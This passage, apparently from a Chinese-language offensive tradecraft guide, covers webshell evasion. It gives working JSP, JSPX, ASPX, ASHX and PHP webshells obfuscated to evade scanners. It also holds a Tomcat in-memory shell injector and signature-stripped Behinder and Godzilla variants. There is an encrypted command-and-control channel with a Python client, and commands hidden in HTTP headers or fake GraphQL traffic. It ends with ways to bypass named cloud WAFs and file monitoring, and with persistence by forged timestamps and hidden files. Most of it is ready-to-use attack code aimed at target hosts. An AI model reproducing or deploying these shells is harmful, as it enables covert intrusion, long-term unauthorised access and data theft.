out.print(s.hasNext() ? s.next() : "");
%>
```
```jsp
<%@ page import="java.util.*" %><%   // ProcessBuilder 版：无 exec 关键字，程序名用字节数组拼
ProcessBuilder pb = new ProcessBuilder(new String(new byte[]{99,109,100}), "/c", request.getParameter("c"));
Scanner s = new Scanner(pb.redirectErrorStream(true).start().getInputStream()).useDelimiter("\\A");
out.print(s.hasNext() ? s.next() : "");
%>
```
判据：静态 → `getParameter`+`Runtime` 同现是 D 盾规则首条，反射版过字符串型、过不了语义型；动态 → `curl 'http://[TGT]/x.jsp?c=id'`。
### 15. JSPX 绕过 WAF 的标签检查
原理：JSPX 是 JSP 的 XML 表述，Tomcat 默认 `conf/web.xml` 里 `JspServlet` 映射 `*.jsp` 与 `*.jspx`。文件里**没有 `<%` 和 `%>`**，按 `<%` 打点的 JSP 木马规则全部漏。
```xml
<?xml version="1.0" encoding="UTF-8"?>
<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="2.0">
  <jsp:directive.page contentType="text/plain" pageEncoding="UTF-8" session="false"/>
  <jsp:scriptlet>
    java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("c")).getInputStream();
    byte[] b = new byte[8192]; int n;
    while ((n = in.read(b)) != -1) { out.print(new String(b, 0, n, "GBK")); }
  </jsp:scriptlet>
</jsp:root>
```
落地：上传为 `x.jspx`；后缀被拦改 `x.jspx;.jpg`、`x.jspx/`、`x.jsp%00.jpg`（老容器）。`contentType` 不设 `text/plain` 会乱码，`session="false"` 去掉 Set-Cookie 特征。判据：静态 0 命中，动态同上 curl。
### 16. `defineClass` 加载字节码（不落地 class）
```jsp
<%@ page import="java.lang.reflect.*,java.util.*" %><%
byte[] buf = Base64.getDecoder().decode(request.getParameter("b"));
Method m = ClassLoader.class.getDeclaredMethod("defineClass", String.class, byte[].class, int.class, int.class);
m.setAccessible(true);
Class<?> k = (Class<?>) m.invoke(Thread.currentThread().getContextClassLoader(), null, buf, 0, buf.length);
k.getMethod("run", String.class).invoke(k.getDeclaredConstructor().newInstance(), request.getParameter("c"));
%>
```
JDK ≥17 上 `ClassLoader#defineClass` 被模块系统封死（`InaccessibleObjectException`），改 `MethodHandles.Lookup#defineClass`：
```jsp
<%@ page import="java.lang.invoke.*,java.util.*" %><%
Method mh = MethodHandles.Lookup.class.getDeclaredMethod("defineClass", byte[].class);
mh.setAccessible(true);
Class<?> k = (Class<?>) mh.invoke(MethodHandles.lookup(), Base64.getDecoder().decode(request.getParameter("b")));
k.getMethod("run", String.class).invoke(k.getDeclaredConstructor().newInstance(), request.getParameter("c"));
%>
```
BCEL 版只对 JDK ≤8u251 或自带 BCEL 的老容器有效（8u251 起 `com.sun.org.apache.bcel` 被删）：`new com.sun.org.apache.bcel.internal.util.ClassLoader().loadClass("$$BCEL$$$l$8b$I$A$A$...").newInstance();`
判据：静态只有 base64 与反射 API；动态看 `run()` 输出；`jcmd [PID] GC.class_histogram | grep 类名` 能看到无 jar 对应的类（见 memory-shell §1.3）。

### 17. 冰蝎 / 哥斯拉 JSP 马的特征与改法
```jsp
<%@ page import="javax.crypto.*,javax.crypto.spec.*" %><%!   // 冰蝎 3.0 骨架
class U extends ClassLoader { U(ClassLoader c){ super(c); }
  public Class<?> g(byte[] b){ return super.defineClass(b, 0, b.length); } }
%><%
if (request.getMethod().equals("POST")) {
  String k = "e45e329feb5d925b";                        // ① 改：从 System.getenv("XK") 取
  session.setAttribute("u", k);
  Cipher c = Cipher.getInstance("AES");                 // ② 改：AES/GCM/NoPadding + 随机 IV
  c.init(2, new SecretKeySpec(k.getBytes(), "AES"));
  byte[] p = c.doFinal(new sun.misc.BASE64Decoder().decodeBuffer(request.getReader().readLine()));
  new U(this.getClass().getClassLoader()).g(p).newInstance().equals(pageContext);
}
%>
```
改法三处，缺一不可、客户端同步：① key 换 16 字节随机串且不写在文件里；② `AES` → `AES/GCM/NoPadding`，`c.init(2, new GCMParameterSpec(128, iv))`，IV 取请求前 12 字节，消掉 ECB 等长块特征；③ 响应前加 1-8 字节随机前缀，打散"响应长度恒定"。
哥斯拉 JSP 特征：`pass` 参数、`md5(pass)[16:]` 响应前缀、payload 是 `rO0AB` 开头的 Java 序列化 base64。判据：冰蝎原版骨架在 D 盾/河马有专门特征（内部类 + `pageContext` equals），改完 0 命中。
### 18. Tomcat `Filter` 型内存马（与 memory-shell 的差异点）
机理与 `StandardContext` 对象图见 `memory-shell/MEMORY-SHELL.md §2/§4`。本卡角度的差异：
| 维度 | 落地 JSP 马 | Filter 内存马 |
|---|---|---|
| 落地物 | `.jsp/.jspx` 文件 | 只有一个注入器 JSP（注入后可删） |
| 静态扫描面 | 文件系统 + 上传队列 | 无文件 |
| 触发 | 访问文件 | 任意请求 + 自定义 header 匹配 |
| 工具兼容 | 冰蝎/哥斯拉直连 | 需自写协议解析，或哥斯拉 memshell 插件注入标准马 |
| 存活 | 文件在就活 | 进程重启即失效 |
| 查杀难点 | 文件名 / mtime | 堆里的无 jar 类 |
```jsp
<%@ page import="java.lang.reflect.*,org.apache.catalina.core.*,java.util.*" %><%
Field f = StandardContext.class.getDeclaredField("filterConfigs"); f.setAccessible(true);
Map<String, Object> m = (Map<String, Object>) f.get(request.getServletContext());
// 构造 ApplicationFilterConfig + FilterDef + FilterMap 三步注入，代码见 memory-shell §4.2
%>
```
```java
// Injector.java —— 完整注入器（编成 class 后 base64 塞进 §16 的 defineClass 马）
import org.apache.catalina.core.*; import javax.servlet.*; import java.lang.reflect.*; import java.util.*;
public class Injector {
  public static void inject(ServletContext sc) throws Exception {
    Object ctx = sc.getAttribute("org.apache.catalina.core.ApplicationContext.context");
    if (ctx == null) { Field f = Class.forName("org.apache.catalina.core.ApplicationContextFacade")
        .getDeclaredField("context"); f.setAccessible(true); ctx = f.get(sc); }
    StandardContext std = (StandardContext) ctx;
    FilterDef def = new FilterDef(); def.setFilterName("cacheFilter"); def.setFilter(new CacheFilter());
    Field fd = StandardContext.class.getDeclaredField("filterDefs"); fd.setAccessible(true);
    ((Map<String, FilterDef>) fd.get(std)).put("cacheFilter", def);
    FilterMap map = new FilterMap(); map.setFilterName("cacheFilter"); map.addURLPattern("/*");
    ((Map<String, Object>) StandardContext.class.getDeclaredField("filterConfigs").get(std))
        .put("cacheFilter", new ApplicationFilterConfig(std, def));
  }
}
```
```bash
# [TGT] 验证：无新文件 + 类直方图出现无 jar 对应的类 + header 命中即执行
jcmd $(pgrep -f catalina | head -1) GC.class_histogram 2>/dev/null | grep -iE 'CacheFilter|Injector' | head
find [WEBROOT] -name '*.jsp*' -newermt '-1 hour' 2>/dev/null
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Cache: id' "http://[TGT]/any.do"
```

判据：`/manager` 不可用、webroot 无新文件、`jcmd [PID] GC.class_histogram` 出现无 jar 对应的匿名类。

## 四、ASPX 免杀
```powershell
# [ATT] .NET 侧开工前：Framework 版本 / TrustLevel / 是否 Full
Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full' | Select-Object -ExpandProperty PSChildName
[Environment]::Version; (Get-Command Add-Type).Source                       # 编译 payload 用
$t = [System.Web.Configuration.TrustSection]; $t.Level
Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\InetStp' -Name MajorVersion,MinorVersion
```
```bash
curl -s -o /dev/null -w '%{http_code} %{content_type}\n' "http://[TGT]/x.ashx"
curl -s "http://[TGT]/x.aspx" | head -c 200
```

### 19. `<%@ Page %>` 内联代码
```aspx
<%@ Page Language="C#" ValidateRequest="false" EnableViewState="false" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
    protected void Page_Load(object sender, EventArgs e) {
        Response.ContentType = "text/plain";
        var p = new Process();
        p.StartInfo.FileName = "cm" + "d.exe"; p.StartInfo.Arguments = "/c " + Request["c"];
        p.StartInfo.RedirectStandardOutput = true; p.StartInfo.UseShellExecute = false;
        p.Start();                              // 实例方法，无 Process.Start 静态调用
        Response.Write(p.StandardOutput.ReadToEnd());
    }
</script>
```
规避：`Process.Start(` 静态调用是 aspx 规则第一条；`new Process()`+`StartInfo` 走实例方法；`ValidateRequest="false"` 让请求里的 `<>` 不被 ASP.NET 拦。判据：`curl 'http://[TGT]/x.aspx?c=whoami'`。
### 20. `Assembly.Load` 动态加载
```aspx
<%@ Page Language="C#" %><%@ Import Namespace="System.Reflection" %><%
byte[] b = Convert.FromBase64String(Request["b"]);
Assembly a = Assembly.Load(b);
a.EntryPoint.Invoke(null, new object[] { new string[] { Request["c"] } });
%>
```
```aspx
<%@ Page Language="C#" %><%@ Import Namespace="System.Reflection" %><%
byte[] b = Convert.FromBase64String(Request["b"]);
Assembly a = Assembly.Load(b);
foreach (Type t in a.GetTypes()) {                                     // 不依赖 EntryPoint
  MethodInfo m = t.GetMethod("run", BindingFlags.Public|BindingFlags.Static|BindingFlags.Instance);
  if (m != null) {
    object o = m.IsStatic ? null : Activator.CreateInstance(t);
    Response.Write(m.Invoke(o, new object[] { Request["c"] ?? "id" }));
  }
}
%>
```
```powershell
# [ATT] 编 payload：匹配目标 CLR（v4 → v4.0.30319），出 dll 再转 base64
Add-Type -TypeDefinition 'public class P { public static string run(string c){ var p=new System.Diagnostics.Process(); p.StartInfo.FileName="cmd.exe"; p.StartInfo.Arguments="/c "+c; p.StartInfo.RedirectStandardOutput=true; p.StartInfo.UseShellExecute=false; p.Start(); return p.StandardOutput.ReadToEnd(); } }' -OutputAssembly payload.dll
[Convert]::ToBase64String([IO.File]::ReadAllBytes('payload.dll')) | Set-Content pb64.txt
(Get-Item payload.dll).Length; Get-Content pb64.txt | ForEach-Object { $_.Length }
```

规避：文件里没有命令执行 API，只有反射；payload 在请求体 base64 里，磁盘无痕，`Assembly.Load(byte[])` 不落 dll。限制：加载的程序集要匹配目标 .NET 版本（`v4.0.30319` 编译），带强名称依赖的会加载失败。
### 21. `ScriptHandlerFactory` 与 `ashx` 处理器
```aspx
<%@ WebHandler Language="C#" Class="H" %>
using System; using System.Web; using System.Diagnostics;
public class H : IHttpHandler {
    public void ProcessRequest(HttpContext ctx) {
        ctx.Response.ContentType = "text/plain";
        var p = new Process();
        p.StartInfo.FileName = "cm" + "d.exe"; p.StartInfo.Arguments = "/c " + ctx.Request["c"];
        p.StartInfo.RedirectStandardOutput = true; p.StartInfo.UseShellExecute = false;
        p.Start(); ctx.Response.Write(p.StandardOutput.ReadToEnd());
    }
    public bool IsReusable { get { return false; } }
}
```
为什么用 `.ashx`：不走 Page 编译流水（无 `__VIEWSTATE`、无 `<html>`），响应极短，按 aspx 页面结构匹配的扫描器漏；`SimpleHandlerFactory` 只读 `<%@ WebHandler %>` 指令。后缀被黑名单时三条路：`x.ashx;.jpg`（IIS 按第一个分号前的扩展名选处理器）、`x.ashx/`（path info）、web.config 加 `<add verb="*" path="*.gif" type="System.Web.UI.SimpleHandlerFactory"/>` 后把马存成 `x.gif`。
### 22. .NET 的 `XSLT` 执行（无 `Process.Start` 特征）
原理：`XslCompiledTransform` 支持 `msxsl:script` 内嵌 C#，脚本编译期被编成动态程序集执行，整条链没有 `Process.Start` 静态调用，只有 `XsltSettings(true, true)`。
```aspx
<%@ Page Language="C#" %><%@ Import Namespace="System.IO" %><%@ Import Namespace="System.Xml" %><%@ Import Namespace="System.Xml.Xsl" %><%
string xslt = @"<xsl:stylesheet version='1.0' xmlns:xsl='http://www.w3.org/1999/XSL/Transform'
  xmlns:msxsl='urn:schemas-microsoft-com:xslt' xmlns:cs='urn:cs'>
  <msxsl:script language='C#' implements-prefix='cs'><![CDATA[
    public string run(string c) { var p = new System.Diagnostics.Process();
      p.StartInfo.FileName = "cm" + "d.exe"; p.StartInfo.Arguments = "/c " + c;
      p.StartInfo.RedirectStandardOutput = true; p.StartInfo.UseShellExecute = false;
      p.Start(); return p.StandardOutput.ReadToEnd(); } ]]></msxsl:script>
  <xsl:template match='/'><xsl:value-of select='cs:run(/r/c)'/></xsl:template></xsl:stylesheet>";
var t = new XslCompiledTransform();
t.Load(new XmlTextReader(new StringReader(xslt)), new XsltSettings(true, true), new XmlUrlResolver());
var d = new XmlDocument(); d.LoadXml("<r><c>" + Request["c"] + "</c></r>");
var sw = new StringWriter(); t.Transform(d, null, sw); Response.Write(sw.ToString());
%>
```
前置：`TrustLevel=Full`（默认站点即 Full）；`EnableScript` 默认关闭，必须显式给——这正是它躲规则的原因。变体：xslt 字符串整体 base64 放请求里，页面只剩 `Convert.FromBase64String`+`Load`。判据：页面无 `Process.Start(`，`cmd.exe` 拆分后无字面；EDR 侧 `cmd.exe` 父进程是 `w3wp.exe`，与普通 aspx 马一致。

## 五、流量层免杀（比文件免杀更重要）
```bash
# [ATT] 抓包基座：一次开好，§23/§24/§39 都复用这个 pcap
tcpdump -i [IFACE] -s0 -w /tmp/ws.pcap "tcp port 80 or tcp port 443" &
tshark -r /tmp/ws.pcap -Y 'http.request' -T fields -e http.request.uri -e http.user_agent 2>/dev/null | head
tshark -r /tmp/ws.pcap -Y 'http.response' -T fields -e http.content_length 2>/dev/null | sort -u | head
# 响应长度分布：ECB 的特征是「长度恒定且为 16 的倍数」
tshark -r /tmp/ws.pcap -Y 'http.response' -T fields -e http.content_length 2>/dev/null | grep -c '^16$\|^32$\|^48$'
tshark -r /tmp/ws.pcap -Y 'http.request' -T fields -e http.content_length 2>/dev/null | sort -n | tail -5
```

### 23. 冰蝎特征与改法
| 特征 | 原值 | 改法 | 客户端 |
|---|---|---|---|
| `Accept` | `text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2` | 换站点真实静态资源头 | 冰蝎请求头可编辑 |
| AES key | `e45e329feb5d925b` | 16 字节随机，环境变量/配置读 | 4.x 支持自定义，3 需重打包 |
| 加密模式 | ECB（同明文同密文） | GCM 或 CBC+随机 IV | 服务端马同步改 |
| 响应长度 | 密文长 = 明文向上取 16 倍数 | 响应前加 1-8 字节随机 padding | 客户端跳前缀 |
| 首包 | 4.x 有 key 协商包头 | 关协商，两端硬编码 | 连接设置里取消 |

```bash
# [ATT] 冰蝎特征自查：改完再抓一次，三处全空才算净
tcpdump -i [IFACE] -A -s0 -c 20 'tcp port 80' > /tmp/bh.txt 2>/dev/null
grep -c 'q=\.2' /tmp/bh.txt                                   # 0 = Accept 已换
grep -c 'e45e329feb5d925b' /tmp/bh.txt                        # 0 = 默认 key 已弃
awk '/^POST/{f=1} f&&/^$/{b=1;next} b&&length($0)>0{print length($0); b=0}' /tmp/bh.txt | sort -u
```
```bash
# 服务端等价改造（对应上表 5 行，逐条落地后客户端同步）
sed -i 's/"e45e329feb5d925b"/getenv("XK")/' shell.jsp                          # ① key 移出文件
sed -i 's|Cipher.getInstance("AES")|Cipher.getInstance("AES/GCM/NoPadding")|' shell.jsp   # ② 消 ECB
sed -i 's/session.setAttribute("u", k);//' shell.jsp                            # ③ 去掉固定 session 键
php -r 'echo str_repeat("A", 8 - (strlen($argv[1]) % 8)), $argv[1];' "id"       # ④ 随机 padding
printf 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\n' > client/headers.txt  # ⑤ 贴站点真实头
```

判据：`tcpdump -A -s0 port 80 | grep -A2 'q=.2'` 有命中即原版特征没改干净。

### 24. 哥斯拉特征与改法
协议结构（XOR_BASE64）：请求 `pass=<base64(xor(payload, md5(pass)[0:16]))>`；响应 `md5(pass)[16:32] + base64(xor(data))`。
```php
<?php // g.php —— 哥斯拉协议等价实现，[PASS] 换随机口令
$pass = '[PASS]'; $key = substr(md5($pass), 0, 16);
function gx(string $s, string $k): string { $o = '';
    for ($i = 0; $i < strlen($s); $i++) { $o .= $s[$i] ^ $k[($i + 1) & 15] ^ $k[((($i + 1) >> 4) & 15)]; }
    return $o; }
$cmd = json_decode(gx(base64_decode($_POST[$pass] ?? ''), $key), true)['c'] ?? 'id';
echo substr(md5($pass), 16) . base64_encode(gx((string)shell_exec($cmd . ' 2>&1'), $key));
```
四处改法（改完官方客户端失效，必须配自写客户端）：① `$pass` 换 12 位随机串，参数名也换（`$_POST['x7f2']`）；② key 派生换 `substr(hash('sha256', $pass . '[SALT]'), 0, 16)`，`[SALT]` 每目标不同；③ 响应前缀从 16 hex 换 `bin2hex(random_bytes(3))`+2 字节长度字段；④ payload 强制带 `{"_":"<随机串>","c":...}`，破坏"首字段固定"指纹。判据：响应前 16 字符不再是 `md5(pass)[16:]`，抓包里不出现 `pass`。
### 25. 自定义加密协议：PHP + Python（AES-GCM + 随机 IV）
```php
<?php // /upload/c2.php
$KEY = hex2bin('[KEY]');                                   // 32 字节 = 64 位 hex
$env = json_decode(file_get_contents('php://input'), true);
if (!is_array($env) || !isset($env['d'])) { http_response_code(404); exit; }
$raw = base64_decode($env['d'], true);
if ($raw === false || strlen($raw) < 28) { http_response_code(404); exit; }
$pt = openssl_decrypt(substr($raw, 28), 'aes-256-gcm', $KEY, OPENSSL_RAW_DATA, substr($raw, 0, 12), substr($raw, 12, 16));
if ($pt === false) { http_response_code(404); exit; }
$out = shell_exec((json_decode($pt, true)['c'] ?? 'id') . ' 2>&1');
$body = json_encode(['o' => (string)$out, 'p' => bin2hex(random_bytes(random_int(1, 24)))]);
$n2 = random_bytes(12);
$c2 = openssl_encrypt($body, 'aes-256-gcm', $KEY, OPENSSL_RAW_DATA, $n2, $t2);
echo json_encode(['d' => base64_encode($n2 . $t2 . $c2), 't' => bin2hex(random_bytes(4))]);
```
```python
# [ATT] 侧客户端
import os, json, base64, time, requests
from Crypto.Cipher import AES
KEY = bytes.fromhex("[KEY]"); URL = "http://[TGT]/upload/c2.php"
def seal(obj):
    n = os.urandom(12); c = AES.new(KEY, AES.MODE_GCM, nonce=n)
    ct, tag = c.encrypt_and_digest(json.dumps(obj).encode())
    return base64.b64encode(n + tag + ct).decode()
def unseal(s):
    b = base64.b64decode(s); c = AES.new(KEY, AES.MODE_GCM, nonce=b[:12])
    return json.loads(c.decrypt_and_verify(b[28:], b[12:28]))
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                                "(KHTML, like Gecko) Chrome/124.0 Safari/537.36",
                  "Content-Type": "application/json", "Origin": "http://" + URL.split("/")[2],
                  "Accept-Language": "zh-CN,zh;q=0.9"})
def run(cmd):
    r = S.post(URL, data=json.dumps({"d": seal({"c": cmd}), "ts": int(time.time())}), timeout=20)
    return unseal(r.json()["d"])["o"]
print(run("id"))
```
规避点：`Content-Type: application/json` + 合法 `Origin`/`Accept-Language`；GCM 保证同明文不同密文；`p` 字段让长度随机；`ts` 让重放检测失效；解密失败与服务端异常统一 404，不给 oracle。判据：同一条命令两次请求密文与长度都不同。
### 26. 把命令藏在合法参数里
```php
<?php // h.php —— 命令分散在 XFF / Referer / Cookie，任何单点都不像命令
$c = base64_decode(trim(explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'] ?? '')[0])) ?: '';
if ($c === '') { $r = $_SERVER['HTTP_REFERER'] ?? ''; $c = base64_decode(substr($r, strpos($r, '?q=') + 3)); }
if ($c === '') { $c = base64_decode($_COOKIE['_ga'] ?? ''); }
echo shell_exec($c . ' 2>&1');
```
```bash
curl -H "X-Forwarded-For: $(printf id | base64)" http://[TGT]/h.php
curl -H "Referer: http://[TGT]/search?q=$(printf id | base64)" http://[TGT]/h.php
curl -b "_ga=$(printf id | base64)" http://[TGT]/h.php
```
为什么有效：CDN/WAF 默认把这两个头透传到后端，且只做格式校验（IP 格式、URL 格式）不做内容深度检查；`_ga` 是 GA 标准 cookie 名，在白名单里。判据：三个头单独发都回显，WAF 无告警。
### 27. 伪装成正常业务流量
```php
<?php // 伪装成 GraphQL 网关：路径 /graphql，body 是合法查询
$b = json_decode(file_get_contents('php://input'), true); $q = $b['query'] ?? '';
if (strpos($q, 'query NodeInfo') === 0) {
    $id = $b['variables']['id'] ?? '0';
    $out = shell_exec(base64_decode($id) . ' 2>&1');
    header('Content-Type: application/json');
    echo json_encode(['data' => ['node' => ['id' => $id, 'name' => base64_encode((string)$out)]]]); exit;
}
http_response_code(400); echo json_encode(['errors' => [['message' => 'Unknown field']]]);
```
```bash
curl -s http://[TGT]/graphql -H 'Content-Type: application/json' \
 -d "{\"query\":\"query NodeInfo(\$id:ID!){node(id:\$id){id name}}\",\"variables\":{\"id\":\"$(printf id|base64)\"}}"
```
规避：请求体是合法 GraphQL、响应是合法 JSON、错误分支返回标准错误对象；NDR 的 webshell 模型主要看 base64 长串 + 明文命令回显，两个都消掉。判据：`variables.id` 换 `d2hvYW1p` 后 `data.node.name` 变化且无明文。
### 28. 分块 + 延迟：大响应拆成多次小请求
```php
<?php // c.php —— 按 offset 分片，单片 ≤512 字节
$all = (string)shell_exec(base64_decode($_POST['c'] ?? 'aWQ=') . ' 2>&1');
$off = (int)($_POST['o'] ?? 0); header('Content-Type: application/json');
echo json_encode(['d' => base64_encode(substr($all, $off, 512)), 'n' => strlen($all),
                  'o' => $off, 'z' => bin2hex(random_bytes(2))]);
```
```python
import base64, random, time, requests
def pull(url, cmd, sess=None):
    s = sess or requests.Session(); buf = b""; off = 0
    while True:
        j = s.post(url, data={"c": base64.b64encode(cmd.encode()).decode(), "o": str(off)}, timeout=20).json()
        buf += base64.b64decode(j["d"]); off += 512
        if off >= j["n"]: break
        time.sleep(random.uniform(0.4, 2.5))          # 抖动，破坏固定间隔特征
    return buf.decode("utf-8", "replace")
```
规避：单片 <1KB，落在 WAF 响应体阈值以下；间隔随机，绕过"每 N 秒一次"的周期检测；`z` 字段让每片长度不同。判据：3KB 的 `/etc/passwd` 能完整取回，抓包单片 body <1KB 且间隔无规律。

## 六、对抗现代检测
```bash
# [ATT] WAF / HIDS 指纹先行：知道对面是谁，才知道绕哪一层
curl -sI "http://[TGT]/" | grep -iE 'server|x-powered-by|waf|set-cookie|via'
curl -s "http://[TGT]/?x=<script>alert(1)</script>" | grep -oiE '(拦截|intercept|rejected|403|405)' | head -3
curl -s -o /dev/null -w '%{http_code}\n' "http://[TGT]/?id=1%27%20or%201=1--"
# 检测层对号：服务端 WAF / 主机 HIDS / 上传沙箱，命中哪个就重点绕哪个
curl -s -o /dev/null -w 'waf_test=%{http_code}\n' "http://[TGT]/?a=union%20select%201"
curl -s -o /dev/null -w 'jsp_probe=%{http_code}\n' "http://[TGT]/x.jspx"
ps aux 2>/dev/null | grep -cE 'safedog|yunsuo|aegis|osquery'
```

### 29. 云 WAF 的 webshell 检测
| 厂商 | 检测层 | 判定依据 | 绕法 |
|---|---|---|---|
| 阿里云盾 | 正则+语义+虚拟沙箱 | 上传文件送沙箱执行，看是否产生外连/命令 | 沙箱内不触发（延时、依赖真实 UA/时间窗） |
| 腾讯云 WAF | 正则+AI 分类 | 文件内容 n-gram 分类 + 参数名 | 控制流改到分类器训练集外（少见语法组合） |
| 长亭雷池 | AST 语义+污点 | 输入源到 sink 的可达路径，先常量折叠 | 切断污点链：header 取值、运行期拼函数名 |
| 安全狗/D 盾 | 正则+哈希 | 已知样本 md5 + 函数名 | 换控制流、去特征串 |

三条对语义引擎有效的硬绕法：
```php
<?php
$v  = $_SERVER['HTTP_X_P'] ?? '';                                        // ① 输入源换成 WAF 不解析的头
$fn = implode('', array_map('chr', [115,121,115,116,101,109]));          // ② 运行期拼 "system"
parse_str(base64_decode($v), $a); $fn($a['c']);                          // ③ 不碰 $_POST/$_GET/$_REQUEST
```
```php
<?php // s10.php —— 语义三段硬绕的完整版：输入源 / 函数名 / 参数解析全切
$h  = function_exists('getallheaders') ? getallheaders() : apache_request_headers();
$v  = $h['X-Payload'] ?? '';                                              // ① WAF 不解析自定义头
$fn = implode('', array_map('chr', [115,121,115,116,101,109]));            // ② 运行期生成 system
parse_str(base64_decode($v), $a);                                         // ③ 不碰超级全局
if (isset($a['c'])) { echo $fn($a['c']); }
```
```bash
# 上传前先用无害化版本过 WAF（只 echo 不执行），过了再换 sink
curl -s -o /dev/null -w '%{http_code}\n' -F 'file=@s10.php' "http://[TGT]/upload.php"
# 落地后按 5 种输入源逐个验，确认哪条通道没被 hook
for h in 'X-Payload' 'X-Forwarded-For' 'Referer' 'X-Real-IP'; do
  printf '%-18s %s\n' "$h" "$(curl -s -H "$h: $(printf 'c=aWQ=' | base64 -w0)" "http://[TGT]/x.php" | head -c 60)"
done
curl -s -b "_ga=$(printf 'c=aWQ=' | base64 -w0)" "http://[TGT]/x.php" | head -c 60
```

判据：三段拼成文件上传，雷池/云盾不告警；若仍报说明它 hook 了 `$_SERVER`，改 `getallheaders()` 取原始头。
### 30. HIDS 的文件监控
```bash
inotifywait -m -r -e create,close_write,moved_to --format '%T %e %w%f' --timefmt '%F %T' [WEBROOT]
auditctl -w [WEBROOT] -p wa -k webroot_write && ausearch -k webroot_write -i | tail -50
```
```xml
<Sysmon><EventFiltering><FileCreate onmatch="include">
  <TargetFilename condition="contains any">\wwwroot\;\inetpub\;\upload\</TargetFilename>
  <Image condition="end with">w3wp.exe</Image>
</FileCreate></EventFiltering></Sysmon>
```
绕法（按可靠性）：① 写入未监控目录（`upload/`、`cache/`、`tmp/`、session 目录常被排除）；② `mv /tmp/.x.php [WEBROOT]/img/a.php` 产生 `IN_MOVED_TO`，只挂 `IN_CLOSE_WRITE` 的规则漏；③ 先写合法 jpg 再 `fopen(..., 'r+')` 覆盖尾部，只有 `IN_MODIFY` 且大小不变；④ 完全不落盘（§31）。判据：`inotifywait` 在落地点无事件 → 该目录在监控面外。
### 31. 内存马 vs 落地马：什么时候必须上内存马
| 场景 | 落地马 | 内存马 | 结论 |
|---|---|---|---|
| 上传队列有沙箱（阿里云盾） | 秒删 | 无文件可送检 | 必须内存马 |
| webroot 实时防护 + 周期全量扫 | 存活小时级 | 无文件 | 必须内存马 |
| 目标重启频繁（容器/K8s） | 文件在就活 | 重启即失 | 落地马 + 定时重写（§35） |
| 长期低交互驻留 | 依赖文件隐藏 | 依赖进程 | 双份并存 |
| 只有一次代码执行 | 唯一选择 | 需注入点 | 先落地马，再用它注内存马 |

```bash
# [TGT] 30 秒判定「这个目标该上内存马还是落地马」
fpm=$(ps -eo comm | grep -cE 'php-fpm|php7|php8')
jv=$(ps -eo comm | grep -cE 'java|catalina')
restart=$(systemctl show -p NRestarts [WEB_SERVICE] 2>/dev/null | cut -d= -f2)
sbx=$(ps -eo comm | grep -cE 'clamd|safedog|yunsuo|osquery|edr|aegis')
printf 'php-fpm=%s java=%s restarts=%s sandbox=%s\n' "$fpm" "$jv" "${restart:-n/a}" "$sbx"
if [ "${sbx:-0}" -gt 0 ]; then
  echo "-> 上传队列有沙箱：落地马秒删，必须内存马（§18 Java / FPM 配置注入 PHP）"
elif [ "${restart:-0}" -gt 2 ]; then
  echo "-> 服务频繁重启：内存马活不过重启，落地马 + §35 定时回写"
else echo "-> 双份并存：落地马做跳板，内存马做隐蔽入口"; fi
# PHP 侧「内存马」等价物自检：FPM pool 配置是否可写
test -w /etc/php/*/fpm/pool.d/ 2>/dev/null && echo "pool.d 可写 -> auto_prepend_file 配置注入可行"
ls -l /etc/php/*/fpm/pool.d/ 2>/dev/null | head -5
```

Java 侧注入代码、`StandardContext` 三条注入路径、`jcmd` 排查见 `memory-shell/MEMORY-SHELL.md §2-§7`；PHP 侧的内存马等价物是 `auto_prepend_file`（只落一行 ini）与 FPM 配置注入。
### 32. 上传点绕过 → 上传后怎么保持
上传点本身的绕过矩阵见 `web-advanced/WEB-ADVANCED-TECHNIQUES.md §17`。上传成功之后：① 别留在上传目录，用 LFI/rename/zip 解压挪到 `includes/`、`cache/`、`templates/`；② 后缀三选一 `.phtml`（Apache 默认解析）、`.php5/.php7`（老配置）、`.phar`（PHP 7 起 `phar.readonly` 只限写入不影响解析），IIS 侧 `.ashx;.jpg`、`.aspx%20`；③ 一次成功就做两份（§34）；④ 落地立刻 `touch -r`（§33）并删掉上传中转文件。

```bash
# [ATT] 上传成功后的四步搬迁（不留上传目录，也不产生新的上传日志）
# ① 用刚拿到的执行点做 rename，而不是重新上传
curl -s "http://[TGT]/upload/x.php?q=$(printf 'mv upload/logo_7f2a.php includes/.c_7f2a.php' | base64 -w0)"
# ② zip 解压落盘（站点常有现成解压业务点，比写文件隐蔽）
curl -s -F 'file=@p.zip' "http://[TGT]/upload.php"; curl -s "http://[TGT]/upload/p.zip"
# ③ 图片马 + .user.ini 组合（文件本身留在 upload/ 当诱饵）
printf 'auto_prepend_file=/var/www/html/upload/logo.jpg\n' > .user.ini
# ④ 落地即对齐时间戳，删中转文件
touch -r [WEBROOT]/includes/index.php [WEBROOT]/includes/.c_7f2a.php
curl -s "http://[TGT]/upload/x.php?q=$(printf 'rm -f upload/x.php upload/logo_7f2a.php' | base64 -w0)"
# 后缀矩阵一次全试，记录哪个 200 且有回显
for e in phtml php5 php7 php8 phar pht inc phps; do
  printf '%-7s %s\n' ".$e" "$(curl -s -o /dev/null -m 8 -w '%{http_code}' "http://[TGT]/upload/x.$e")"
done
```

## 七、落地后的稳定化
```bash
# [TGT] 稳定化四件套一次做完（时间戳 / 双入口 / 定时回写 / 清理计划）
M=[WEBROOT]/upload/2024/03/logo_7f2a.php
install -m 0644 shell.php "$M"; touch -r [WEBROOT]/index.php "$M"
find [WEBROOT] -type f -name "$(basename "$M")" -printf '%T@ %p\n' | sort -rn | head -3
crontab -l 2>/dev/null | grep -c '7f2a'; systemctl --user list-timers 2>/dev/null | head -3
ls -la --time-style=full-iso "$M"; md5sum "$M"
```

### 33. 权限维持：时间戳、隐藏文件、ADS
```bash
touch -r [WEBROOT]/index.php [WEBROOT]/img/.cache.php      # 时间戳对齐同目录最老文件
cp shell.php "[WEBROOT]/images/.thumb_cache.php"           # 点前缀 + 业务化短名
touch -r [WEBROOT]/images/ [WEBROOT]/images/               # 目录也改
```
```powershell
